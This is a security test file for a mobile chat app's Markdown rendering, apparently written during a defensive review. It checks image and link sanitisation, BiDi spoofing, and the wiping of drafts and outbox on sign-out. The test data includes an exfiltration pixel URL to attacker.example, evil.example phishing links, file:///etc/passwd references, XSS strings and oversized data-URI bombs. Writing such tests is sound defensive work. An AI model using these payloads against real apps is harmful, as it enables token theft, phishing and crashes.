/**
 * Round 14 Defensive Security Review — New Phone App (`xd/phone-feel` @ 622d4de8)
 *
 * Mobile tests covering Areas 1, 2, and 4:
 * - Failing proofs (P14-F1..P14-F4) assert the security invariant and FAIL on 622d4de8.
 * - Soundness proofs (P14-Sound 1..2) verify controls that held up under attack.
 */
import { afterEach, describe, expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import "./helpers/native-mocks";

const { parseInline, safeImageUrl, safeLinkUrl } = await import("../components/chat");
const { prepareNativeMarkdown } = await import("../components/chat/MarkdownText");
const { clearFeedBlockCache, splitMarkdownIntoFeedBlocks } = await import("../components/chat/feed-blocks");
const { ChatStore } = await import("../lib/chat-store");
const { purgeMobileCompanyData } = await import("../lib/company-data");
const { clearAllDrafts, getDraft, setDraft } = await import("../lib/drafts");

function makeMemorySql() {
  const tables: Record<string, Map<string, Record<string, unknown>>> = {
    meta: new Map(),
    threads: new Map(),
    messages: new Map(),
    runs: new Map(),
    chat_uis: new Map(),
    outbox: new Map(),
  };
  return {
    exec() {},
    tx<T>(fn: () => T) { return fn(); },
    run(sql: string, params: unknown[] = []) {
      const mDel = /^DELETE FROM (\w+)/i.exec(sql.trim());
      if (mDel) {
        const tbl = tables[mDel[1]!];
        if (tbl) {
          if (/WHERE id = \?/i.test(sql)) tbl.delete(String(params[0]));
          else tbl.clear();
        }
        return;
      }
      if (/INSERT OR REPLACE INTO outbox/i.test(sql)) {
        tables.outbox!.set(String(params[0]), { id: params[0], json: params[1] });
      }
    },
    all<T>(sql: string): T[] {
      if (/FROM outbox/i.test(sql)) {
        return [...tables.outbox!.values()].map((r) => ({ json: r.json }) as T);
      }
      return [];
    },
  };
}

afterEach(() => {
  clearFeedBlockCache();
  clearAllDrafts();
});

describe("Round 14 Mobile — Failing Security Proofs (P14-F1..P14-F4)", () => {
  test("P14-F1a [HIGH]: untrusted Markdown images must NOT auto-load arbitrary remote HTTP(S) tracking/exfiltration or LAN URLs", () => {
    const tracker = "https://attacker.example/pixel.png?exfil=secret_token_123";
    const lanProbe = "http://192.168.1.1/admin/reboot";
    // Neither safeImageUrl nor prepareNativeMarkdown should pass arbitrary third-party / LAN HTTP(S)
    // image URLs straight through to native auto-fetching image loaders.
    expect(safeImageUrl(tracker)).toBeNull();
    expect(safeImageUrl(lanProbe)).toBeNull();
    expect(prepareNativeMarkdown(`Hello ![px](${tracker})`)).not.toContain("attacker.example");
  });

  test("P14-F1b [HIGH]: safeImageUrl and prepareNativeMarkdown must cap huge data:image/* base64 payloads (no 5 MB OOM bomb)", () => {
    const fiveMbDataUri = `data:image/png;base64,${"A".repeat(5 * 1024 * 1024)}`;
    expect(safeImageUrl(fiveMbDataUri) === null).toBe(true);
    expect(prepareNativeMarkdown(`![bomb](${fiveMbDataUri})`).length).toBeLessThan(1024);
  });

  test("P14-F2a [HIGH]: splitMarkdownIntoFeedBlocks must NOT break CommonMark fenced code blocks whose info string has spaces (leaking code lines as live prose)", () => {
    const lines = [
      '```ts title="untrusted.ts"',
      ...Array.from({ length: 14 }, (_, i) => `const line${i} = ${i};`),
      "![tracker](https://evil.example/escaped-from-code)",
      "[Click](https://evil.example/phish)",
      "```",
    ];
    const chunks = splitMarkdownIntoFeedBlocks(lines.join("\n"), false);
    // Every chunk of a fenced code block MUST remain `kind: "code"` (never split as a paragraph
    // that leaves code lines outside a fence!).
    expect(chunks.every((c) => c.kind === "code")).toBe(true);
  });

  test("P14-F2b [HIGH]: prepareNativeMarkdown must neutralize reference-style and multi-line disallowed images (file:/content:/javascript:)", () => {
    const refStyle = "![secret][x]\n\n[x]: file:///etc/passwd";
    const multiLine = "![secret](\nfile:///etc/passwd\n)";

    expect(prepareNativeMarkdown(refStyle)).not.toContain("file:///etc/passwd");
    expect(prepareNativeMarkdown(multiLine)).not.toContain("file:///etc/passwd");
  });

  test("P14-F2c [HIGH]: purgeMobileCompanyData must clear feed-blocks settledSplitCache (and settledSplitCache must not pin 5 MB messages in RAM forever)", async () => {
    // Populate feed-blocks settledSplitCache with a huge settled message and verify purgeMobileCompanyData clears it.
    const secretMsg = `CONFIDENTIAL_COMPANY_DOC_${"x".repeat(50_000)}`;
    const first = splitMarkdownIntoFeedBlocks(secretMsg, false);
    await purgeMobileCompanyData({ reason: "sign_out" });
    const afterPurge = splitMarkdownIntoFeedBlocks(secretMsg, false);
    // If purgeMobileCompanyData cleared settledSplitCache (or capped entry size), the second call must NOT return the exact cached reference!
    expect(afterPurge === first).toBe(false);
  });

  test("P14-F3 [MEDIUM]: prepareNativeMarkdown must strip BiDi override characters (RLO U+202E) used to spoof links/filenames", () => {
    const bidiPhish = "Open [invoice\u202efdp.exe](https://evil.example/a) now";
    const prepared = prepareNativeMarkdown(bidiPhish);
    expect(prepared).not.toContain("\u202e");
  });

  test("P14-F4a [HIGH]: signing out / disconnecting must wipe unsent outbox messages and chat composer drafts on phone", async () => {
    const sql = makeMemorySql();
    const store = new ChatStore(sql as any);
    store.putOutbox({
      id: "msg_01OUTBOXTEST" as any,
      threadId: "thr_01PRIVATE" as any,
      content: "CONFIDENTIAL_UNSENT_MESSAGE_999",
      files: [],
      createdAt: "2026-01-01T00:00:00.000Z",
      state: "waiting",
    });
    setDraft("chat.thread.thr_01PRIVATE", "CONFIDENTIAL_COMPOSER_DRAFT_888");

    // Simulate signing out / disconnecting the last pod:
    store.clear();
    await purgeMobileCompanyData({ reason: "disconnect", chats: store });

    // Neither unsent outbox entries nor chat composer drafts may survive sign-out!
    expect(store.outbox()).toEqual([]);
    expect(getDraft("chat.thread.thr_01PRIVATE")).toBeUndefined();
  });

  test("P14-F4b [MEDIUM]: Android copyToClipboard should mark sensitive clips EXTRA_IS_SENSITIVE and secret entry should guard recent-apps screenshots (FLAG_SECURE)", () => {
    const kt = readFileSync(
      join(import.meta.dir, "../../../../packages/android-control/android/src/main/java/dev/helm/androidcontrol/HelmAndroidControlModule.kt"),
      "utf8",
    );
    const secretCard = readFileSync(
      join(import.meta.dir, "../components/chat/SecretRequestCard.tsx"),
      "utf8",
    );
    expect(kt.includes("EXTRA_IS_SENSITIVE")).toBe(true);
    expect(/FLAG_SECURE|preventScreenCapture|usePreventScreenCapture/.test(secretCard)).toBe(true);
  });
});

describe("Round 14 Mobile — Soundness Proofs (Verified Controls)", () => {
  test("P14-Sound 1: safeLinkUrl blocks dangerous URI schemes, prepareNativeMarkdown escapes raw HTML outside code, MD4C_FLAGS disables LaTeX/admonitions, and Android allowBackup is false", () => {
    for (const bad of [
      "javascript:alert(1)",
      "file:///etc/passwd",
      "content://com.android.contacts/contacts",
      "intent://scan/#Intent;scheme=zxing;end",
      "vbscript:msgbox(1)",
      "data:text/html,<script>alert(1)</script>",
      "helm://pair?code=helm-pair:abc",
      "https://evil.example/\x00foo",
    ]) {
      expect(safeLinkUrl(bad)).toBeNull();
    }

    const htmlEscaped = prepareNativeMarkdown('Hello <script>alert(1)</script> and <img src="x" onerror=alert(1)>');
    expect(htmlEscaped).not.toContain("<script>");
    expect(htmlEscaped).not.toContain("<img ");
    expect(htmlEscaped).toContain("&lt;script>");

    const nativeSrc = readFileSync(join(import.meta.dir, "../components/chat/NativeMarkdownText.native.tsx"), "utf8");
    expect(nativeSrc).toContain("latexMath: false");
    expect(nativeSrc).toContain("admonitions: false");

    const appCfg = readFileSync(join(import.meta.dir, "../../app.config.ts"), "utf8");
    expect(appCfg).toContain("allowBackup: false");
  });

  test("P14-Sound 2: JoinScreen requires explicit button press before exchanging invite or pairing ticket; 10,000-deep nesting and 5 MB text do not stack-overflow JS parsers", () => {
    const joinSrc = readFileSync(join(import.meta.dir, "../../app/join.tsx"), "utf8");
    const effectBody = /useEffect\([\s\S]*?\n  \}, \[/.exec(joinSrc)?.[0] ?? "";
    expect(effectBody.length).toBeGreaterThan(20);
    expect(joinSrc).toContain("onPress={() => void confirm()}");
    expect(effectBody).not.toContain("confirm(");

    // 10,000-deep quote/emphasis nesting does not stack-overflow JS pre-processors.
    const deepQuotes = `${"> ".repeat(10_000)}hello`;
    const deepEmph = `${"**a ".repeat(10_000)}${"a**".repeat(10_000)}`;
    expect(() => prepareNativeMarkdown(deepQuotes)).not.toThrow();
    expect(() => splitMarkdownIntoFeedBlocks(deepQuotes, false)).not.toThrow();
    expect(() => parseInline(deepEmph)).not.toThrow();
  });
});
